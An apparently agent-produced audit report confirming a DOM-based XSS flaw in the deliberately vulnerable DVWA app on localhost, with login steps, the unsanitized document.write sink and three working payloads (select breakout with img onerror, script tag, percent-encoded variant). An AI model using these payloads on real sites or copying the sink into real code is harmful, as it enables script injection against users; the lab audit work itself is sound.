# H11 Audit — Independent reproduction

**Hypothesis:** A client-side script at `vulnerabilities/xss_d/` writes a URL parameter into the DOM without sanitization, enabling DOM-based XSS.  
**Class:** xss-dom  
**Location:** `vulnerabilities/xss_d/`  
**Auditor method:** independent-subagent (no verifier evidence consulted)  
**Target:** `http://localhost:4280` (security=low)  
**Date:** 2026-08-02

## Setup (own session)

1. GET `/login.php` → CSRF `user_token` + `PHPSESSID`.
2. POST `username=admin&password=password&Login=Login&user_token=…` → 302 to `index.php`.
3. POST `/security.php` with `security=low` → security cookie low.
4. Authenticated requests use `PHPSESSID` + `security=low`.

## Independent test plan

Success criteria (designed cold from the hypothesis alone):

1. Live page at `/vulnerabilities/xss_d/` serves client-side JS that reads a URL parameter and writes it into the DOM.
2. That write path does not encode/sanitize the parameter at security=low.
3. Attacker-controlled markup placed in that parameter is emitted raw by the sink (so a browser would parse/execute it as HTML/JS).

No browser automation with cookie injection was reliable enough here for a live `alert()`; confirmation uses live HTML fetch of the sink + independent source review + a faithful Node simulation of the exact page script.

## Execution

### A. Live page delivers the DOM sink (security=low)

```
GET /vulnerabilities/xss_d/?default=AUDITMARKER_H11_XYZ
Cookie: PHPSESSID=…; security=low
```

HTTP 200. Response body includes (verbatim from live target):

```html
<select name="default">
<script>
if (document.location.href.indexOf("default=") >= 0) {
var lang = document.location.href.substring(document.location.href.indexOf("default=")+8);
document.write("<option value='" + lang + "'>" + decodeURI(lang) + "</option>");
document.write("<option value='' disabled='disabled'>----</option>");
}
    
document.write("<option value='English'>English</option>");
document.write("<option value='French'>French</option>");
document.write("<option value='Spanish'>Spanish</option>");
document.write("<option value='German'>German</option>");
</script>
</select>
```

Observations:

- `AUDITMARKER_H11_XYZ` does **not** appear in the server HTML (expected for pure DOM XSS: the parameter is only consumed client-side from `document.location.href`).
- Sink is `document.write` with concatenation of unsanitized `lang` into both an attribute and element body.
- `decodeURI(lang)` further expands percent-encoded attack payloads before write.
- Live page counts: `document.write` ×6, `decodeURI` ×1, `default=` present in script.

### B. Server-side level gate (low = no filter)

Live:

```
GET /vulnerabilities/view_source.php?id=xss_d&security=low
```

Shows `vulnerabilities/xss_d/source/low.php` as:

```php
<?php

# No protections, anything goes

?>
```

Independent source clone (`targets/dvwa/vulnerabilities/xss_d/`):

- `index.php` builds the page body with the same client script; at low it includes `low.php` then sets `$decodeURI = "decodeURI"` so the sink uses `decodeURI(lang)`.
- `source/low.php` has no server-side validation of `default`.
- Data flow (client): `location.href` → substring after `default=` → `decodeURI` → `document.write` into `<option>` with **no** HTML encoding.

### C. Faithful sink simulation (exact live script logic)

Re-ran the live page’s JavaScript in Node with two auditor-chosen payloads:

**Payload 1 — select breakout + event-handler XSS**

URL:  
`/vulnerabilities/xss_d/?default=English</option></select><img id=h11auditxss src=x onerror=alert(1)>`

`document.write` output (first emission):

```html
<option value='English</option></select><img id=h11auditxss src=x onerror=alert(1)>'>English</option></select><img id=h11auditxss src=x onerror=alert(1)></option>
```

- `UNESCAPED_MARKUP: true` (`<img … onerror=…>`)
- `SELECT_BREAKOUT: true` (`</select>` closes the control; injected node sits outside the option context)

**Payload 2 — script tag**

URL:  
`/vulnerabilities/xss_d/?default=English<script>alert(document.domain)</script>`

Output contains raw:

```html
<option value='English<script>alert(document.domain)</script>'>English<script>alert(document.domain)</script></option>
```

User-controlled `<script>…</script>` is written without encoding.

**Payload 3 — percent-encoding + decodeURI**

`default=English%3Cimg%20src=x%20onerror=alert(1)%3E` → after `decodeURI`, write contains literal  
`<img src=x onerror=alert(1)>` (encoding is reversed by the page itself).

## Verdict

**audited-confirmed**

The live application at `vulnerabilities/xss_d/` (security=low) serves client-side code that takes the `default` query string from `document.location.href` and passes it through `decodeURI` into `document.write` with no sanitization. Low-level PHP adds no server-side protections. Independent simulation of that exact sink shows unescaped attacker HTML (including `</select><img … onerror=…>` breakout) is written into the DOM. That is classic DOM-based XSS.

Note: full in-browser script execution (e.g. popup from `alert`) was not exercised end-to-end due to limited cookie-aware browser automation against `localhost:4280`; the vulnerability class is established by live sink delivery + source + faithful execution of the same JS. Evidence is sufficient to confirm the finding.
